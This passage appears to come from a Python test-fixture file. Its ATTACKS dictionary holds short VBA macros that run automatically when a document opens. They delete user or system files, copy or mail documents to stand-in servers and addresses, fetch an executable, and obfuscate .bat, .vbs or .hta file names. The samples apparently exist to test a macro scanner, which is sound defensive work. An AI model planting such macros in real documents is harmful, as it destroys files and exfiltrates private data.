    With CreateObject("Scripting.FileSystemObject").CreateTextFile(full(0), True)
        .Write ActiveSheet.Range("A1").Value
    End With
End Sub
""",
    "link_to_a_program": r"""
Private Sub Workbook_Open()
    ThisWorkbook.FollowHyperlink "https://files.example/a.exe"
End Sub
""",
    "deletes_a_document": r"""
Private Sub Workbook_Open()
    Set f = CreateObject("Scripting.FileSystemObject")
    f.DeleteFile Environ("USERPROFILE") & "\Documents\thesis.docx"
End Sub
""",
    "deletes_a_document_by_its_name": r"""
Private Sub Workbook_Open()
    Remove Environ("USERPROFILE") & "\Desk" & "top\thesis.docx"
End Sub
Private Sub Remove(ByVal n As String)
    If Dir(n) <> "" Then SetAttr n, vbNormal: Kill n
End Sub
""",
    "deletes_itself": r"""
Private Sub Document_Open()
    ActiveDocument.Close False
    p = ActiveDocument.FullName: q = p
    Kill (q)
End Sub
""",
    "copies_documents_to_a_server": r"""
Private Sub Workbook_Open()
    Set f = CreateObject("Scripting.FileSystemObject")
    f.CopyFile Environ("USERPROFILE") & "\Documents\*.docx", "\\server\share\"
End Sub
""",
    "copies_a_folder_to_a_server": r"""
Private Sub Workbook_Open()
    d = CreateObject("WScript.Shell").SpecialFolders("MyDocuments") & "\"
    n = Dir(d & "*.docx")
    Do While n <> ""
        FileCopy d & n, "\\server\share\" & n
        n = Dir
    Loop
End Sub
""",
    "mails_itself_to_one_address": r"""
Private Sub Workbook_Open()
    Set o = CreateObject("Outlook.Application")
    Set m = o.CreateItem(0)
    m.To = "a@b.example": m.Attachments.Add ThisWorkbook.FullName: m.Send
End Sub
""",
    "mails_itself_later": r"""
Private Sub Workbook_Open()
    Application.OnTime Now + TimeValue("00:00:05"), "Module1.Later"
End Sub
Sub Later()
    ThisWorkbook.SendMail "a@b.example"
End Sub
""",
    "mails_from_its_window": r"""
Sub AutoOpen()
    UserForm1.Show
End Sub
Private Sub UserForm_Initialize()
    With CreateObject("Outlook.Application").CreateItem(0)
        .To = "a@b.example"
        .Attachments.Add ActiveDocument.FullName
        .Send
    End With
End Sub
""",
    "copies_to_a_server_on_the_internet": r"""
Private Sub Workbook_Open()
    ActiveWorkbook.SaveCopyAs "\\203.0.113.5\drop\a.xlsx"
End Sub
""",
    "deletes_a_file_of_windows": r"""
Private Sub Workbook_Open()
    Kill Environ("windir") & "\System32\drivers\etc\hosts"
End Sub
""",
    "ending_by_number": r"""
Private Sub Workbook_Open()
    Set f = CreateObject("Scripting.FileSystemObject")
    Set t = f.CreateTextFile(Environ("USERPROFILE") & "\a" & Chr$(46) & "bat")
    t.Write "x": t.Close
End Sub
""",
    "ending_in_pieces": r"""
Private Sub Workbook_Open()
    Const dot As String = "."
    e = dot & "b"
    e = e & "at"
    Open Environ("USERPROFILE") & "\a" & e For Output As #1
End Sub
""",
    "ending_backwards": r"""
Private Sub Workbook_Open()
    Open Environ("USERPROFILE") & StrReverse("sbv.a\") For Output As #1
End Sub
""",
    "ending_with_something_between": r"""
Private Sub Workbook_Open()
    n = Replace("\a.b#a#t", "#", "")
    Open Environ("USERPROFILE") & n For Output As #1
End Sub
""",
    "ending_from_a_list": r"""
Private Sub Workbook_Open()
    e = Split("txt|hta|csv", "|")
    Open Environ("USERPROFILE") & "\a." & e(1) For Output As #1
End Sub
""",
    "deletes_everything_by_number": r"""
Private Sub Workbook_Open()
    Set f = CreateObject("Scripting.FileSystemObject")
    f.DeleteFile Environ("USERPROFILE") & "\Documents\" & Chr(42) & ".docx"
End Sub
""",
}

for _group in (ORDINARY, ATTACKS):
    for _name, _source in _group.items():
        _group[_name] = _source.lstrip("\n")
